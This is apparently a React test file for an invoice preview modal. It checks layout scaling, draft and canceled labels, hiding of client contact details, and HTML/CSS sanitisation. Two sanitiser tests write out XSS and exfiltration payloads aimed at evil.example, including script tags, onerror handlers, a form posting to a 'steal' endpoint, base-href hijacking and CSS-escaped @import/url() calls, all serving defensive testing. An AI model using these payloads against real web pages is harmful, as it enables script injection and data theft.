import React from 'react';
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { fireEvent, render, screen, waitFor } from '@testing-library/react';
import InvoicePreviewModal from './InvoicePreviewModal';

describe('InvoicePreviewModal', () => {
    const originalInnerWidth = window.innerWidth;

    beforeEach(() => {
        Object.defineProperty(window, 'innerWidth', {
            configurable: true,
            value: 375,
        });
    });

    afterEach(() => {
        Object.defineProperty(window, 'innerWidth', {
            configurable: true,
            value: originalInnerWidth,
        });
    });

    it('renders preview html inside a fixed A4 page scaled to the viewport', async () => {
        render(
            <InvoicePreviewModal
                isOpen
                onClose={vi.fn()}
                title="Invoice Preview"
                htmlContent={'<div><h1>INVOICE</h1><p>Invoice: #INV-0160</p></div>'}
            />
        );

        const previewFrame = screen.getByTestId('invoice-preview-frame');
        const previewPage = screen.getByTestId('invoice-preview-page');
        const previewShell = screen.getByTestId('invoice-preview-shell');

        await waitFor(() => {
            expect(previewPage.style.transform).toContain('scale(');
        });

        expect(screen.getByText('Preview note')).toBeInTheDocument();
        expect(screen.getByText('The final generated PDF can vary slightly from the preview below.')).toBeInTheDocument();
        expect(previewShell).toHaveClass('bg-white');
        expect(previewShell).toHaveClass('overflow-x-auto');
        expect(previewShell).toHaveClass('overflow-y-hidden');
        expect(previewPage.style.width).toBe('794px');
        expect(previewPage.style.minHeight).toBe('1123px');
        expect(previewFrame.style.width).toBe('375px');
        expect(previewPage).toHaveClass('overflow-visible');
        expect(previewPage).toHaveTextContent('Invoice: #INV-0160');
    });

    it('allows horizontal scrolling when preview content is wider than the modal body', async () => {
        render(
            <InvoicePreviewModal
                isOpen
                onClose={vi.fn()}
                title="Invoice Preview"
                htmlContent={'<div class="invoice-document"><div>Wide preview</div></div>'}
            />
        );

        const previewFrame = screen.getByTestId('invoice-preview-frame');
        const invoiceDocument = document.querySelector('.invoice-document');

        Object.defineProperty(invoiceDocument, 'scrollWidth', {
            configurable: true,
            get: () => 1000,
        });

        Object.defineProperty(invoiceDocument, 'scrollHeight', {
            configurable: true,
            get: () => 1123,
        });

        fireEvent(window, new Event('resize'));

        await waitFor(() => {
            expect(previewFrame.style.width).toBe('473px');
        });
    });

    it('omits client contact person and email from the fallback invoice to section', () => {
        render(
            <InvoicePreviewModal
                isOpen
                onClose={vi.fn()}
                title="Invoice Preview"
                invoice={{
                    invoiceNumber: 'INV-0162',
                    date: '2026-05-19',
                    client: {
                        name: 'Healthbrain GmbH',
                        contactPerson: 'Urs Wittwer',
                        email: 'uwittwer@gmail.com',
                        address: 'Alte Langackerstrasse 89',
                        city: 'Herrliberg',
                        state: 'ZH',
                        zip: '8704',
                    },
                    tasks: [],
                    totalHours: 0,
                    total: 0,
                    currency: 'CHF',
                }}
            />
        );

        expect(screen.getByText('Healthbrain GmbH')).toBeInTheDocument();
        expect(screen.getByText('Alte Langackerstrasse 89')).toBeInTheDocument();
        expect(screen.queryByText('Urs Wittwer')).not.toBeInTheDocument();
        expect(screen.queryByText('uwittwer@gmail.com')).not.toBeInTheDocument();
    });

    it('uses Draft wording for a saved draft fallback preview', () => {
        render(<InvoicePreviewModal isOpen onClose={vi.fn()} invoice={{ status: 'draft', invoiceNumber: 'DRAFT-1' }} />);
        expect(screen.getByRole('dialog', { name: 'Draft Preview - DRAFT-1' })).toBeVisible();
        expect(screen.getByRole('heading', { name: 'DRAFT', exact: true })).toBeVisible();
        expect(screen.getByText('Draft #DRAFT-1')).toBeVisible();
    });

    it('renders an optional download action in the default footer', () => {
        const onDownload = vi.fn();

        render(
            <InvoicePreviewModal
                isOpen
                onClose={vi.fn()}
                title="Template Preview"
                htmlContent={'<div><h1>INVOICE</h1></div>'}
                onDownload={onDownload}
                downloadLabel="Download Sample PDF"
            />
        );

        fireEvent.click(screen.getByRole('button', { name: 'Download Sample PDF' }));

        expect(onDownload).toHaveBeenCalledTimes(1);
    });

    it('sanitizes untrusted HTML, event handlers, forms, and external CSS imports before rendering preview HTML', () => {
        render(
            <InvoicePreviewModal
                isOpen
                onClose={vi.fn()}
                title="Invoice Preview"
                htmlContent={`
                    <style>@import url(https://evil.example/a.css); .invoice-document { background: url(https://evil.example/leak); color: #111827; }</style>
                    <div class="invoice-document">
                        <base href="https://evil.example/" />
                        <form action="https://evil.example/steal"><input name="secret" /></form>
                        <iframe src="https://evil.example/frame"></iframe>
                        <img src="x" onerror="window.__xss=true" />
                        <script>window.__xssScript=true;</script>
                        <p>Safe Content</p>
                    </div>
                `}
            />
        );

        const previewPage = screen.getByTestId('invoice-preview-page');
        expect(previewPage).toHaveTextContent('Safe Content');
        expect(previewPage.querySelector('script')).toBeNull();
        expect(previewPage.querySelector('iframe')).toBeNull();
        expect(previewPage.querySelector('form')).toBeNull();
        expect(previewPage.querySelector('base')).toBeNull();
        const img = previewPage.querySelector('img');
        expect(img?.getAttribute('onerror')).toBeNull();
        const styleEl = previewPage.querySelector('style');
        expect(styleEl).not.toBeNull();
        expect(styleEl?.textContent || '').toContain('[data-testid="invoice-preview-page"]');
        expect(styleEl?.textContent || '').not.toContain('@import');
        expect(styleEl?.textContent || '').not.toContain('https://evil.example');
    });

    it('preserves leading invoice styles, scopes rules, neutralizes CSS escapes and fixed overlays (CRIT-09)', () => {
        render(
            <InvoicePreviewModal
                isOpen
                onClose={vi.fn()}
                title="Invoice Preview"
                htmlContent={`<style>.invoice-document { color: #111827; } body { display: none; } @\\69mport "https://evil.example/x.css"; .bg { background: u\\72l(https://evil.example/b); position: fixed; z-index: 999999; }</style><div class="invoice-document" style="position: fixed; background-image: u\\72l(https://evil.example/c);"><span>Styled</span></div>`}
            />
        );

        const previewPage = screen.getByTestId('invoice-preview-page');
        const styleEl = previewPage.querySelector('style');
        expect(styleEl).not.toBeNull();
        const cssText = styleEl?.textContent || '';
        expect(cssText).toContain('[data-testid="invoice-preview-page"] .invoice-document');
        expect(cssText).not.toMatch(/(^|[^a-zA-Z0-9_-])body\s*\{/);
        expect(cssText).not.toContain('@import');
        expect(cssText).not.toContain('https://evil.example');
        expect(cssText).not.toContain('position: fixed');
        const docEl = previewPage.querySelector('.invoice-document');
        expect(docEl?.getAttribute('style') || '').not.toContain('position: fixed');
        expect(docEl?.getAttribute('style') || '').not.toContain('https://evil.example');
    });

    it('identifies canceled invoices as read-only historical records', () => {
        render(
            <InvoicePreviewModal
                isOpen
                onClose={vi.fn()}
                invoice={{
                    invoiceNumber: 'INV-CANCELED',
                    status: 'canceled',
                    canceledAt: new Date('2026-07-14T08:30:00Z').getTime(),
                    cancellationReason: 'Duplicate invoice',
                }}
                htmlContent={'<div><h1>CANCELED</h1><p>Invoice: #INV-CANCELED</p></div>'}
            />
        );

        expect(screen.getByText('Canceled invoice')).toBeInTheDocument();
        expect(screen.getByText(/read-only historical record/i)).toBeInTheDocument();
        expect(screen.getByText(/Duplicate invoice/)).toBeInTheDocument();
    });
});
